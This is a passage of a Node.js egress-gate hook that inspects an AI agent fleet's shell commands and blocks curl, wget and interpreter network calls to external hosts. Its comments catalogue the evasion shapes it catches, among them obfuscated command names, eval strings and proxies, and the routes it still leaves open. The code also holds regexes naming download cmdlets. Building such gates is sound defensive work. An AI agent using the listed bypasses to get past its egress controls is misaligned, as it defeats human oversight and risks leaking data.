#!/usr/bin/env node
// PreToolUse hook (Bash): blocks the NAMED egress shapes the command-name deny list lets through.
// EGRESSPARSER923, owner GO for scope (a) only (2026-09-23).
//
// The deny list (agent-scaffold.ts, BASH_EGRESS_DENY) matches COMMAND NAMES with globs and has no
// negation, so it cannot say "any http EXCEPT localhost". Its own comment names what passes:
// plain-http external fetches, interpreter one-liners (python3 -c, node -e), and a URL hidden in a
// shell variable. This hook closes those three shapes, plus the heredoc-fed interpreter, by PARSING
// the command:
//   1. curl to an EXTERNAL destination: a scheme-bearing URL (http:// included, which the deny list
//      cannot cover), and any positional / --url / proxy argument even WITHOUT a scheme;
//   2. an interpreter one-liner (python/node/perl/ruby/php/deno/bun with -c/-e/-r/--eval, PowerShell
//      with -Command) whose code uses a network primitive and carries an EXTERNAL URL;
//   3. either of the above when the URL sits in a variable ASSIGNED IN THE SAME COMMAND. A `for`
//      loop word list and the stdin of a `while read` loop (here-string or heredoc) count as such
//      assignments, split on whitespace the way a default `read` splits a line;
//   4. (EGRESSHEREDOC924, kanban 4c108004) a heredoc / here-string that IS an interpreter's program
//      (`python3 - <<'PY'`, `node <<EOF`, `powershell.exe -Command - <<'PS'`): its body is judged
//      exactly like a one-liner body (2.). For a shell (bash/sh/zsh/dash/ksh) the body gets the whole
//      analysis, as if it were the command itself.
//   5. wget, read exactly like curl (1.): it left the deny list, because a name rule cannot let a
//      vendor host through and every sanctioned release download was refused with it. curl https://
//      left the deny list for the same reason, so for both verbs THIS hook is now the gate, on the
//      main agent too (its own config dir only, never the owner's shared ~/.claude). Long options are
//      resolved by prefix the way curl and wget do, an unknown or ambiguous one denies, a wget -e
//      command outside a small allow list denies, and so does a proxy / rc-file variable assigned in
//      a command that runs either verb (#1931 review);
//   6. a command line given to a shell as a string (`bash -c '...'`, `sh -lc "..."`, `eval '...'`,
//      `trap '...' SIG`) gets the whole analysis, like a heredoc fed to a shell (4.). A shell that
//      reads its program from a substitution (`bash <(...)`, `bash < <(...)`) denies, like one
//      reading it from a pipe (8.), and so does one whose program file is a descriptor (/dev/stdin,
//      /dev/fd/N, /proc/PID/fd/N) unless a heredoc / here-string on it was judged (#1931 review 6).
//   7. (#1931 delta review 5529333917) a SHELL FUNCTION defined in the command: each call is judged
//      as the function body with the call's arguments in $1..$9 (like `sh -c`); a function that would
//      deny and is named anywhere but a plain call (eval, trap, export -f) denies;
//   8. curl / wget STARTED BY ANOTHER PROGRAM from its arguments or its input (xargs, parallel,
//      find -exec, watch, su -c, flock, cp of the binary ...): any curl / wget word among the
//      arguments of a command outside NAMES_ONLY denies, fail closed, and a shell reading its program
//      from a pipe denies;
//   9. a command word bash EXPANDS (`$X`, brace expansion, a glob): if it can be curl or wget, it
//      denies. A command of quoted words only (`"$@"`, `"${X[@]}"`) is read too, and "$@" / $* split
//      into words the way bash splits them; next to an IFS assignment any `$` command word denies;
//      an alias whose value names curl / wget denies (#1931 delta review 5572280679).
//  10. a subshell paren needs no space: `(curl URL)` is read as `curl URL`.
// The command word is found past assignments, shell keywords and the PREFIX_WORDS commands with
// their own options (timeout, stdbuf, nice, nohup, env, sudo, command, exec, time, builtin), on every
// path.
// FALSE-POSITIVE POLICY. A body that uses a network primitive is denied for ANY external URL in it,
// even when the call goes to localhost and the URL is only payload or a comment: the one-liner rule,
// applied to heredoc bodies. ONE relaxation, from the maintainers' decision on #1669 (2026-10-06): a
// PYTHON heredoc that merely MENTIONS a primitive and a URL in TEXT (the file it writes, a comment)
// is not a call and passes. "Text" is decided by reading the program with its string literals and
// comments blanked: a primitive that survives is code and the old rule applies. The relaxation is
// OFF, and the old whole-text rule decides, for any body that (a) holds a construct that can RUN a
// string or load code (exec, eval, compile, __import__, importlib, getattr, globals, subprocess,
// os.system ... see PY_DYNAMIC), (b) imports anything outside PY_PLAIN_MODULES (so a module the
// heredoc just wrote cannot be imported to do the call), (c) has an f-string (it runs its braces,
// so its content stays code) with unbalanced braces, or a string the scan cannot read to its end.
// Not relaxed: perl, ruby, php, deno, bun, PowerShell, and one-liners (-c, -e). A written script
// that is RUN BY ANOTHER COMMAND is the "network calls inside a script file" family below: the hook
// never sees it, and the relaxation does not change that, it only stops denying the WRITE of it.
// SECOND relaxation (card 95474362, Brainy 7089): a Python or node program fed on stdin (`python3 - <<'PY'`,
// `node <<'EOF'`, a here-string) is judged by its LITERAL CALL TARGET, not by every URL in its text: a
// vendor call whose JSON payload carries a redirect URL is data, not a destination. It holds only when
// every network call (urllib.request urlopen / Request, requests.get/post/..., node fetch) names a plain
// string literal, there is one destination in all and it is local or a vendor host, and nothing in the
// program or the command opens another route (a proxy of any kind, a handler / opener / session, the
// environment, a name, f-string or concatenation as target, a dynamic construct, another network name,
// an unlisted import). Anything else is the old whole-text rule, unchanged. The same program, with a
// proxy variable in the command or set in its code, now denies whenever it uses the network, with or
// without an external URL: a proxy reroutes a literal vendor target (see pythonLiteralDestinations).
// localhost / 127.0.0.1 / [::1] ALWAYS pass: the dashboard's own calls (memory, kanban, message
// queue, approvals) go over http://localhost and a gate that cut them would silence the fleet.
// Hosts are cut with a regex, not URL(), so http://localhost:$PORT stays local, while
// localhost.evil.com and localhost@evil.com are external.
//
// PRIVATE NETWORK (maintainer decision on #1611, 2026-09-27): agents may reach private network
// targets from the shell. Local, besides the loopback names above, is decided by the LITERAL host
// string only, never by DNS: a canonical dotted-quad IPv4 in 10/8, 172.16/12, 192.168/16 or 127/8, a
// bracketed IPv6 in fc00::/7 (ULA) or fe80::/10 (link-local), or a name whose LAST label is `local`
// (mDNS, e.g. nas.local). A public name that happens to resolve to a private address stays external
// (nas.example.com), and so does every IPv4 spelling a resolver reads differently from how it looks
// (0x0a.0.0.1, 012.0.0.1, 167772161, 10.1) -- fail closed. 169.254/16 is deliberately NOT local:
// it carries the cloud instance-metadata endpoint. 100.64/10 (CGNAT) is not RFC 1918 and stays
// external. A single-label name (nas, xlocal) is external too: the resolver may complete it through
// a search domain to anywhere.
//
// HOW IT READS THE COMMAND: structure from the MASKED text (maskInertLiterals blanks quoted strings
// and heredoc bodies, length-preserving), so a `curl` or `;` inside a quoted argument or a heredoc
// is not a command; the URL from the ORIGINAL text of the same span, and the command word as bash
// runs it (unquoted, variables expanded: `"curl"`, `cu''rl`, `C=curl; $C` are curl). Line continuation
// and heredoc bounds (operator, delimiter word, body, terminator line) come from ONE source, the shared
// lexer of scripts/shell-line-join.mjs (joinShellLines, shellContext; card 0983a3fc), never from a tag
// regex here; where this parser's own walk and the lexer disagree on a heredoc, or a body line equals the
// delimiter but for blanks, the command denies (AmbiguousShellSyntax). A heredoc body is read only
// where it is stdin to an interpreter or a `read` loop (4. and 3.); to anything else (`cat <<EOF`,
// `curl --data-binary @- <<'JSON'`) it stays inert text.
//
// WHAT THIS DOES NOT CLOSE -- said here so nobody reads "merged" as "closed" (owner/Marveen 29047):
// the name-and-shape list will never be complete. Still open, by family:
//   - network calls INSIDE a script file: the hook sees only the outer command line;
//   - a program that reaches an interpreter through a PIPE or a file rather than through a heredoc /
//     here-string attached to the interpreter itself;
//   - for an INTERPRETER one-liner (not curl / wget): values bound by builtins other than `for` and a
//     plain `read`, loop input from a file or a pipe, and a URL not literally in the command. For
//     curl and wget all of these DENY since #1931 round 3: a destination host still holding a `$`
//     after the command's own assignments and loops are expanded is computed at run time and
//     denied, a substitution's place included (`curl $(echo URL)`, `H=$(cat f); curl "http://$H"`).
//     The cost, measured on 1546 fleet curl/wget commands: a URL read from the vault into a
//     variable and then fetched (`U=$(curl .../api/vault/...); curl "$U/..."`) is denied too;
//   - an rc file written by an EARLIER call: ~/.wgetrc and ~/.curlrc are read by every wget / curl
//     run and can set a proxy or extra URLs. Assigning WGETRC / CURL_HOME / HOME in the command is
//     denied (5.), the default file itself is not checked;
//   - a REDIRECT: wget follows one by default and curl with -L, to a host the command never names.
//     The vendor host is trusted to that extent;
//   - a network primitive given a bare host and port with no URL scheme (socket-level connects): the
//     body scan finds destinations by URL scheme only;
//   - an interpreter body that reaches the network without a recognised primitive name (a subprocess
//     running a downloader, a browser driver, encoded or obfuscated code such as -EncodedCommand);
//   - a copy or link of the curl / wget binary made by an EARLIER call: this command never names it
//     (making the copy in the same command denies, 8., `cp $(which curl) x` included);
//   - other programs that run a command line from their own language: awk system(), vim -c '!...',
//     osascript do shell script, make -f <(...): the interpreter-subprocess family, tracked in #2008;
//   - every other network-capable binary (git, pip, npm, ssh, scp, rsync, dig ...).
// Closing those is direction (b): an allowlist / network-level gate, not this hook.
//
// Fail-open on unparseable input or an internal error (logged): a crashed gate must not silence the
// fleet. EXCEPT a command naming curl or wget, which denies on either (with the switch on this hook is
// their only gate), and a nesting too deep to read, which denies. Every DENY is appended to the block log.
import { readFileSync, appendFileSync, realpathSync, mkdirSync, lstatSync } from 'node:fs'
import { fileURLToPath } from 'node:url'
import { isAbsolute, dirname, join, resolve } from 'node:path'
import { homedir } from 'node:os'
import { altReadings, bothCaseReadings, caseTracker, everyReading, heredocReadings, maskInertLiterals } from '../self-pace-gate.mjs'
import { joinShellLines, shellContext, CTX_CLASS } from '../shell-line-join.mjs'

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..', '..')
export const BLOCK_LOG = process.env.BASH_EGRESS_BLOCK_LOG || join(ROOT, 'store', 'bash-egress-blocks.jsonl')
// EGRESSVENDOR925: vendor-API hosts a Bash call may reach (owner decision, per install).
// store/egress-vendor-hosts.json = { "hosts": ["api.elevenlabs.io"] }. EXACT host match only:
// no wildcard, no suffix match, no subdomain inheritance -- `elevenlabs.io.evil.com` and
// `x.api.elevenlabs.io` are other hosts. A missing or unreadable file, or an entry that is not
// a plain DNS name, means no exception: today's behaviour (deny). This is NOT
// store/egress-allowlist.json -- that one is the WebFetch / quarantine-reader list.
// AGENTEGRESS1111: BASH_EGRESS_AGENT_VENDOR_HOSTS adds the agent's hosts and domains to the
// global lists. BASH_EGRESS_VENDOR_HOSTS still only overrides the global path; the agent list
// never replaces it, and only an absolute path to a regular file contributes exceptions.
export const VENDOR_HOSTS_PATH = process.env.BASH_EGRESS_VENDOR_HOSTS || join(ROOT, 'store', 'egress-vendor-hosts.json')
export const AGENT_VENDOR_HOSTS_PATH = process.env.BASH_EGRESS_AGENT_VENDOR_HOSTS || ''
// EGRESSCURLK1020: the one file a curl config may take its Authorization header from (see
// curlConfigFromPrintf). STORE_DIR is always <root>/store. Tests point it elsewhere.
// A relative path is resolved against the hook's cwd (the payload's), set by the entry point.
let dashboardTokenPaths = null
let hookCwd = null
export function setDashboardTokenPath(p) { dashboardTokenPaths = p === null ? null : new Set([p]) }
export function setHookCwd(cwd) { hookCwd = typeof cwd === 'string' && cwd.startsWith('/') ? cwd : null }
function tokenPaths() {
  if (dashboardTokenPaths) return dashboardTokenPaths
  const p = process.env.BASH_EGRESS_DASHBOARD_TOKEN || join(ROOT, 'store', '.dashboard-token')
  dashboardTokenPaths = new Set([p])
  try { dashboardTokenPaths.add(realpathSync(p)) } catch { /* not there: the literal path only */ }
  return dashboardTokenPaths
}
// A plain DNS name: labels of [a-z0-9-], no leading/trailing hyphen, at least one dot, a letter TLD.
// Not an IP, not localhost, no `*`, no leading dot, no port, no userinfo.
const VENDOR_HOST = /^(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z]{2,63}$/
export function parseVendorHosts(raw) {
  const list = raw && typeof raw === 'object' && Array.isArray(raw.hosts) ? raw.hosts : []
  return new Set(list.filter((h) => typeof h === 'string' && VENDOR_HOST.test(h)))
}
export function loadVendorHosts(path = VENDOR_HOSTS_PATH) {
  try { return parseVendorHosts(JSON.parse(readFileSync(path, 'utf-8'))) } catch { return new Set() }
}
// OPTIONAL, opt-in (#1611, a policy proposal): the same file may also carry
// `"domains": ["example.com"]` -- a listed domain OR any subdomain of it passes. The match is on a
// LABEL boundary: `api.example.com` matches `example.com`, while `evilexample.com`,
// `example.com.evil.net` and `example.com@evil.net` (whose host is evil.net) do not. Entries are
// shape-checked exactly like "hosts" (a plain DNS name: no wildcard, no leading dot, no IP, no
// port, no userinfo), so an IP or `*.x` can never widen the list. A missing key, a malformed
// file, or an entry that is not a plain DNS name adds nothing: today's behaviour. Kept separate
// from "hosts" on purpose, so an existing exact entry never silently becomes a suffix rule.
export function parseVendorDomains(raw) {
  const list = raw && typeof raw === 'object' && Array.isArray(raw.domains) ? raw.domains : []
  return new Set(list.filter((h) => typeof h === 'string' && VENDOR_HOST.test(h)))
}
export function loadVendorDomains(path = VENDOR_HOSTS_PATH) {
  try { return parseVendorDomains(JSON.parse(readFileSync(path, 'utf-8'))) } catch { return new Set() }
}
// AGENTEGRESS1111: read both keys from the same object, rejecting symlinks and relative paths.
export function loadAgentVendorLists(path = AGENT_VENDOR_HOSTS_PATH) {
  try {
    if (path && isAbsolute(path) && lstatSync(path).isFile()) {
      const raw = JSON.parse(readFileSync(path, 'utf-8'))
      return { hosts: parseVendorHosts(raw), domains: parseVendorDomains(raw) }
    }
  } catch { /* AGENTEGRESS1111: an unreadable agent list adds no exceptions. */ }
  return { hosts: new Set(), domains: new Set() }
}
export function hostInDomains(host, domains) {
  for (const d of domains) if (host === d || host.endsWith(`.${d}`)) return true
  return false
}
// EGRESSMEASURE1025: a MEASURE-ONLY host class (owner decision A, 2026-10-25), so the fleet can read
// the response headers of its own product (app.marveen.io) without that host being a vendor host
// that any method, body, header or cookie may reach. store/egress-measure-hosts.json =
// { "hosts": ["app.marveen.io"] }, the same exact-host shape check as the vendor list (no wildcard,
// no suffix, no subdomain). A listed host is NOT added to the vendor hosts: classify() keeps denying
// it. The only thing that passes is ONE command of exactly this shape, checked before classify():
//   curl -q [ -s | -S | -sS | -Ss | --silent | --show-error | -I | --head | -i | --include
//           | -D - | --dump-header - | -o /dev/null | --output /dev/null
//           | -m N | --max-time N | --connect-timeout N | -X GET|HEAD | --request GET|HEAD ]... <one https URL>
// - `curl` itself, first word, nothing before it (no env assignment, no path, no prefix word);
// - `-q` as the FIRST argument, so ~/.curlrc is not read (an rc file could add data, headers, a
//   cookie jar or a config);
// - no other option at all: no -d/--data*/-F/-T (a body), -H/-b/-u/-K/--config (a header, a cookie,
//   credentials, a config), -L (a redirect to another host), -x/--resolve/--connect-to (another
//   route), -w, -e, -A;
// - exactly one URL: https, a listed host, no userinfo, no port, no backslash, no curl glob;
// - none of the shell's own syntax in the whole text: no $ ` ( ) < > | ; & \ { } [ ] * ~ newline,
//   so there is no second command, no substitution, no redirection and no expansion to read.
// Anything else falls through to classify(), which denies a measure host like any other. Every
// command that passes here is appended to MEASURE_LOG: when, from where, the host, the path and the
// query's length (never its text).
export const MEASURE_HOSTS_PATH = process.env.BASH_EGRESS_MEASURE_HOSTS || join(ROOT, 'store', 'egress-measure-hosts.json')
export const MEASURE_LOG = process.env.BASH_EGRESS_MEASURE_LOG || join(ROOT, 'store', 'bash-egress-measure.jsonl')
export function loadMeasureHosts(path = MEASURE_HOSTS_PATH) {
  try { return parseVendorHosts(JSON.parse(readFileSync(path, 'utf-8'))) } catch { return new Set() }
}
const MEASURE_FORBIDDEN = /[$`()<>|;&\\{}[\]*~\n\r]/
const MEASURE_FLAGS = new Set(['-s', '-S', '-sS', '-Ss', '--silent', '--show-error', '-I', '--head', '-i', '--include'])
const MEASURE_VALUE_FLAGS = new Map([
  ['-D', (v) => v === '-'], ['--dump-header', (v) => v === '-'],
  ['-o', (v) => v === '/dev/null'], ['--output', (v) => v === '/dev/null'],
  ['-m', (v) => /^\d{1,3}$/.test(v)], ['--max-time', (v) => /^\d{1,3}$/.test(v)],
  ['--connect-timeout', (v) => /^\d{1,3}$/.test(v)],
  ['-X', (v) => v === 'GET' || v === 'HEAD'], ['--request', (v) => v === 'GET' || v === 'HEAD'],
])
const MEASURE_URL = /^https:\/\/[a-z0-9.-]+(?:\/[A-Za-z0-9._~!'+,=:@%/-]*)?(?:\?[A-Za-z0-9._~!'+,=:@%/?-]*)?$/
// The measure-only verdict: { host, path } when the command is exactly the allowed shape for a listed
// host, null otherwise (null never allows anything: classify() then judges the command as before).
export function measureOnly(command, measureHosts) {
  if (typeof command !== 'string' || measureHosts.size === 0) return null
  const text = command.trim()
  if (text === '' || MEASURE_FORBIDDEN.test(text)) return null
  const w = shellWords(text)
  if (w[0] !== 'curl' || w[1] !== '-q') return null
  let url = null
  for (let i = 2; i < w.length; i++) {
    const a = w[i]
    if (MEASURE_FLAGS.has(a)) continue
    const check = MEASURE_VALUE_FLAGS.get(a)
    if (check) { if (i + 1 >= w.length || !check(w[i + 1])) return null; i++; continue }
    if (a.startsWith('-')) return null
    if (url !== null) return null
    url = a
  }
  if (url === null || !MEASURE_URL.test(url)) return null
  let u
  try { u = new URL(url) } catch { return null }
  if (u.protocol !== 'https:' || u.username || u.password || u.port || !measureHosts.has(u.hostname)) return null
  // The query's LENGTH, never its text (Marveen 45624): enough to tell a token-carrying link from a
  // bare one. Counted on the command's own spelling, not u.search: WHATWG re-encodes ' in a query.
  const q = url.indexOf('?')
  return { host: u.hostname, path: u.pathname, query: u.search !== '', queryLength: q === -1 ? 0 : url.length - q - 1 }
}
const LOCAL_HOSTS = new Set(['localhost', '127.0.0.1', '[::1]', '::1'])
// One-liner URL schemes: every network scheme libcurl speaks (minus file:, and ipfs:/ipns:, which
// resolve through a gateway, not the literal host). A one-liner reaches all of them through a curl
// binding (PHP curl_exec, pycurl) or a stream wrapper (PHP ftps://, Perl LWP gopher://), so an
// http/ftp-only list let `php -r '...curl_init("sftp://host/")...curl_exec(...)'` out untouched.
// CDPSUTI1126 (P2): wss? is a scheme too (a WebSocket to a DevTools port)
const URL_RE =/\b(?:https?|wss?|ftps?|sftp|scp|tftp|smbs?|dict|gophers?|imaps?|pop3s?|smtps?|ldaps?|telnet|mqtt|rtsp):\/\/[^\s'"`<>\\)]+/gi
const INTERPRETER = /^(?:python(?:\d+(?:\.\d+)?)?|node(?:js)?|perl|ruby|php|deno|bun|powershell(?:\.exe)?|pwsh(?:\.exe)?)$/
const CODE_FLAG = new Set(['-c', '-e', '-E', '-r', '--eval', '-p', '--print', 'eval'])
// PowerShell (WSL reaches the Windows side with powershell.exe): its code flag is -Command (any
// case, any unambiguous prefix down to -c), and its network primitives are cmdlets and aliases that
// NET_PRIMITIVE does not name. `curl` / `wget` are listed here ONLY: in PowerShell they are aliases
// of Invoke-WebRequest, while in a Python body a "curl" word is a subprocess carrying data.
const POWERSHELL = /^(?:powershell|pwsh)(?:\.exe)?$/i
const PS_CODE_FLAG = /^-c(?:o(?:m(?:m(?:a(?:n(?:d)?)?)?)?)?)?$/i
const PS_NET_PRIMITIVE = /\b(?:Invoke-WebRequest|Invoke-RestMethod|iwr|irm|curl|wget|Start-BitsTransfer|Net\.WebClient|DownloadString|DownloadFile|Net\.Http\.HttpClient|Net\.Sockets)\b/i
function hasCodeFlag(cmd, args) {
  return args.some((w) => CODE_FLAG.has(w) || (POWERSHELL.test(cmd) && PS_CODE_FLAG.test(w)))
}
function usesNetwork(cmd, text) {
  return NET_PRIMITIVE.test(text) || (POWERSHELL.test(cmd) && PS_NET_PRIMITIVE.test(text))
}

// --- Python heredoc: code versus text (maintainer decision on #1669) --------------------------------
const PYTHON = /^python(?:\d+(?:\.\d+)?)?$/
// Valid string prefixes, any case: r, b, u, f, and the two-letter br / rb / fr / rf.
const PY_STRING_PREFIX = /^(?:[rR][bBfF]?|[bB][rR]?|[uU]|[fF][rR]?)$/
// Constructs that can turn a string into running code, load code, start a process or open a URL. Read on
// the program with its literals blanked, so the NAME is what is seen. Never complete, by design: it is the
// first of two fences, the module allowlist below is the second, and both fall back to the OLD rule.
const PY_DYNAMIC = new RegExp('\\b(?:exec|eval|compile|__import__|importlib|import_module|getattr|setattr|delattr|globals|locals|vars|' +
  '__builtins__|builtins|__dict__|__loader__|runpy|subprocess|pty|ctypes|pickle|marshal|timeit|cProfile|profile|pdb|code|codeop|' +
  'webbrowser|multiprocessing|system|popen|startfile|exec[lv]\\w*|spawn\\w*|fork\\w*|posix_spawn\\w*)\\b')
// Modules a file-writing script plainly uses. Anything else, a module the heredoc may just have written
// included, sends the body back to the old whole-text rule.
const PY_PLAIN_MODULES = new Set(['os', 'sys', 'json', 're', 'pathlib', 'datetime', 'time', 'textwrap', 'shutil', 'csv', 'io',
  'hashlib', 'base64', 'collections', 'itertools', 'math', 'string', 'tempfile', 'glob', 'argparse', 'html', 'unicodedata', 'uuid',
  'random', 'statistics', 'zipfile', 'tarfile', 'difflib', 'pprint', 'typing', 'dataclasses', 'functools', 'operator', 'enum', 'fnmatch'])
// The program with its string literals and comments blanked (newlines kept), or null when the scan cannot
// vouch for where a string ends. An f-string is NOT blanked: it runs its braces, so its text counts as code.
export function pythonCodeOnly(text, blankFStrings = false) {
  const out = []
  const n = text.length
  let i = 0
  while (i < n) {
    const c = text[i]
    if (c === '#') {
      let j = text.indexOf('\n', i)
      if (j === -1) j = n
      out.push(' '.repeat(j - i)); i = j; continue
    }
    if (c !== '"' && c !== "'") { out.push(c); i++; continue }
    let k = i
    while (k > 0 && /[A-Za-z0-9_]/.test(text[k - 1])) k--
    const word = text.slice(k, i)
    if (word !== '' && !PY_STRING_PREFIX.test(word)) return null   // return"x", ab"x": not a plain literal
    const triple = text.startsWith(c.repeat(3), i)
    const delim = triple ? c.repeat(3) : c
    let j = i + delim.length
    let closed = false
    while (j < n) {
      if (text[j] === '\\') { j += 2; continue }
      if (text.startsWith(delim, j)) { closed = true; break }
      if (!triple && text[j] === '\n') return null                // unterminated single-line string
      j++
    }
    if (!closed) return null
    const body = text.slice(i + delim.length, j)
    if (/[fF]/.test(word) && !blankFStrings) {
      // Brace balance: an unbalanced f-string means this scan ended it where Python (3.12 allows the same
      // quote inside the braces) did not, and from there on the scan would be blanking real code.
      const open = (body.match(/\{/g) ?? []).length, close = (body.match(/\}/g) ?? []).length
      if (open !== close) return null
      out.push(delim + body + delim)
    } else {
      out.push(delim + body.replace(/[^\n]/g, ' ') + delim)
    }
    i = j + delim.length
  }
  return out.join('')
}
function pythonImportsPlain(code) {
  for (const raw of code.split(/[\n;]/)) {
    const st = raw.trim()
    if (!/\bimport\b/.test(st)) continue
    let m
    if ((m = /^import\s+(.+)$/.exec(st))) {
      for (const part of m[1].split(',')) if (!PY_PLAIN_MODULES.has(part.trim().split(/\s+/)[0].split('.')[0])) return false
    } else if ((m = /^from\s+([\w.]+)\s+import\b/.exec(st))) {
      if (!PY_PLAIN_MODULES.has(m[1].split('.')[0])) return false
    } else return false                                           // `try: import x`, `x = 1; import` glued forms
  }
  return true
}
// Does this Python body USE the network, as opposed to MENTION it? Only a primitive in CODE counts, and
// only when nothing in the body can run a string or load code (see the header).
function pythonUsesNetwork(text) {
  // Python reads identifiers as NFKC, so a fullwidth `ｅｘｅｃ(...)` is `exec(...)`: normalize first, or
  // the fence below does not see it. The fallback rule reads the normalized text too, which is stricter.
  text = text.normalize('NFKC')
  const code = pythonCodeOnly(text)
  if (code === null || PY_DYNAMIC.test(code) || !pythonImportsPlain(code)) return NET_PRIMITIVE.test(text)
  return NET_PRIMITIVE.test(code)
}
// --- Literal destinations of an interpreter heredoc (card 95474362, Brainy 7089) ----------------------
// The whole-text rule reads EVERY external URL in a network-using heredoc as a destination, so a vendor
// call whose JSON payload merely CARRIES a redirect URL was denied. This section reads the destination
// from the program instead, in one shape that can be proven and nothing else: a Python or node program
// fed on stdin whose every network call names a plain string literal as its target, one destination
// in all, local or vendor. It only ever returns a host list or null; null (anything unproven, any doubt)
// leaves the whole-text rule in charge, so this can turn a deny into an allow only for such a program.
// What is read: Python `urllib.request.urlopen("<url>", ...)`, `urlopen(Request("<url>", ...))`,
// `urlopen(<name>)` for a name assigned once from a literal Request and never touched otherwise,
// `requests.get/post/put/patch/delete/head/options("<url>", ...)` and `requests.request("<VERB>", "<url>",
// ...)`; node `fetch("<url>", ...)`. What denies it (null): a target that is not one plain literal
// (name, f-string / template, concatenation, keyword url=), any other network name or import, a
// handler / opener / session / proxy, os.environ / putenv, `**` in a call, dynamic constructs
// (PY_DYNAMIC; node eval, Function, constructor, process, require outside fs / path, import, computed
// string keys), a second destination. A redirect the vendor host answers is followed, as with curl -L:
// the vendor host is trusted to that extent. Node's http(s).request is NOT read: it stays on the old rule.
const LITERAL_URL = /^https?:\/\/(\[[0-9A-Fa-f:.]+\]|[A-Za-z0-9.-]+)(?::\d{1,5})?(?:[/?#][^\s\\'"`<>]*)?$/i
// { host, authority } of a plain http(s) URL literal with no userinfo, or null.
function literalAuthority(s) {
  const m = LITERAL_URL.exec(s)
  if (!m) return null
  return { host: m[1].toLowerCase(), authority: /^[a-z]+:\/\/([^/?#]*)/i.exec(s)[1].toLowerCase() }
}
function skipBlank(s, i) {
  while (i < s.length && /\s/.test(s[i])) i++
  return i
}
// The `)` that closes the `(` at code[open], or -1. `code` has its string literals blanked.
function closeParen(code, open) {
  let depth = 0
  for (let i = open; i < code.length; i++) {
    if (code[i] === '(') depth++
    else if (code[i] === ')' && --depth === 0) return i
  }
  return -1
}
// A single-line, escape-free quoted literal that STARTS at code[i] (code = the program with string bodies
// blanked, same offsets as text): { content, end } or null. Python allows an r / u prefix; no f, b, triple.
function plainLiteralAt(code, text, i, python) {
  const m = (python ? /^[rRuU]?(["'])/ : /^(["'])/).exec(code.slice(i, i + 2))
  if (!m) return null
  const q = m[1]
  const open = i + m[0].length - 1
  if (code.startsWith(q.repeat(3), open)) return null
  const close = code.indexOf(q, open + 1)
  if (close === -1) return null
  const content = text.slice(open + 1, close)
  if (/[\\\n\r]/.test(content)) return null
  return { content, end: close + 1 }
}
// After a first argument that ended at `end`: the next significant character is `,` or the call's own `)`.
const argEndsAt = (code, end, close) => { const k = skipBlank(code, end); return code[k] === ',' || (code[k] === ')' && k === close) }
const blankSpans = (s, spans0) => { const a = s.split(''); for (const [x, y] of spans0) for (let k = x; k < y; k++) if (a[k] !== '\n') a[k] = ' '; return a.join('') }

const PY_ODD_CHARS = /[\x00\x0b\x0c\x85\p{Zl}\p{Zp}]|\r(?!\n)/u
const PY_NET_IMPORTS = new Set(['urllib.request', 'urllib.parse', 'urllib.error', 'requests'])
const PY_FROM_NAMES = { request: ['urlopen', 'Request'], parse: ['urlencode', 'quote', 'quote_plus', 'unquote', 'urlparse', 'urljoin', 'parse_qs'], error: ['HTTPError', 'URLError'] }
// pythonImportsPlain, plus the few network imports this section reads (and never with `as`).
function pythonImportsRelaxed(code) {
  for (const raw of code.split(/[\n;]/)) {
    const st = raw.trim()
    if (!/\bimport\b/.test(st)) continue
    let m
    if ((m = /^import\s+(.+)$/.exec(st))) {
      for (const part of m[1].split(',')) {
        const p = part.trim()
        if (PY_NET_IMPORTS.has(p)) continue
        if (/\bas\b/.test(p) && /urllib|requests/.test(p)) return false
        if (!PY_PLAIN_MODULES.has(p.split(/\s+/)[0].split('.')[0])) return false
      }
    } else if ((m = /^from\s+urllib\.(request|parse|error)\s+import\s+(\w+(?:\s*,\s*\w+)*)$/.exec(st))) {
      for (const name of m[2].split(',')) if (!PY_FROM_NAMES[m[1]].includes(name.trim())) return false
    } else if ((m = /^from\s+([\w.]+)\s+import\b/.exec(st))) {
      if (!PY_PLAIN_MODULES.has(m[1].split('.')[0])) return false
    } else return false
  }
  return true
}
// Names that open a second route to a destination: handlers / openers / sessions / connections, the
// request attributes that rewrite a target, the environment, dunders.
const PY_RELAX_FORBIDDEN = /\b(?:environ\w*|putenv|unsetenv|\w*[Hh]andler\w*|\w*[Oo]pener\w*|\w*[Pp]roxy\w*|\w*[Pp]roxies\w*|trust_env|full_url|selector|\w*[Hh]ost\w*|\w*[Ss]ession\w*|\w*[Cc]onnection\w*|adapters|mount|socket\w*|ssl\w*|__(?!name__)\w+__)\b/
const PY_CALL = /(?<![\w.])(?:urllib\.request\.)?(urlopen|Request)\s*\(|(?<![\w.])requests\.(get|post|put|patch|delete|head|options|request)\s*\(/g
const PY_REQUEST_AT = /(?:urllib\.request\.)?Request\s*\(/y
// The destinations (host names, one authority at most) of a Python program whose every network call
// names a plain literal, or null. `source` is the program text as the interpreter reads it.
export function pythonLiteralDestinations(source) {
  if (source !== source.normalize('NFKC') || PY_ODD_CHARS.test(source)) return null
  const text = source
  const code = pythonCodeOnly(text)                       // f-string bodies stay: they run their braces
  const codeP = pythonCodeOnly(text, true)                // f-strings blanked too: call sites are read here
  if (code === null || codeP === null || code.length !== text.length || codeP.length !== text.length) return null
  if (PY_DYNAMIC.test(code) || !pythonImportsRelaxed(code)) return null
  if (PY_RELAX_FORBIDDEN.test(code) || /proxy|proxies/i.test(text)) return null
  const covered = []
  const dests = []
  const uses = []                                         // { name, at }: urlopen(<name>)
  for (const m of codeP.matchAll(PY_CALL)) {
    const open = m.index + m[0].length - 1
    const close = closeParen(codeP, open)
    if (close === -1 || /\*\*/.test(codeP.slice(open, close))) return null
    const i = skipBlank(codeP, open + 1)
    const fn = m[2] ? `requests.${m[2]}` : m[1]
    let lit
    if (fn === 'requests.request') {
      const verb = plainLiteralAt(codeP, text, i, true)
      if (!verb || !/^[A-Za-z]+$/.test(verb.content)) return null
      const k = skipBlank(codeP, verb.end)
      if (codeP[k] !== ',') return null
      lit = plainLiteralAt(codeP, text, skipBlank(codeP, k + 1), true)
    } else if (fn === 'urlopen') {
      lit = plainLiteralAt(codeP, text, i, true)
      if (!lit) {
        PY_REQUEST_AT.lastIndex = i
        const r = PY_REQUEST_AT.exec(codeP)
        if (r) {
          // urlopen(Request(...)): the Request call is a site of its own; nothing else may follow it in the argument.
          const rc = closeParen(codeP, i + r[0].length - 1)
          if (rc === -1 || !argEndsAt(codeP, rc + 1, close)) return null
          covered.push([m.index, m.index + m[0].length])
          continue
        }
        const id = /[A-Za-z_]\w*/y
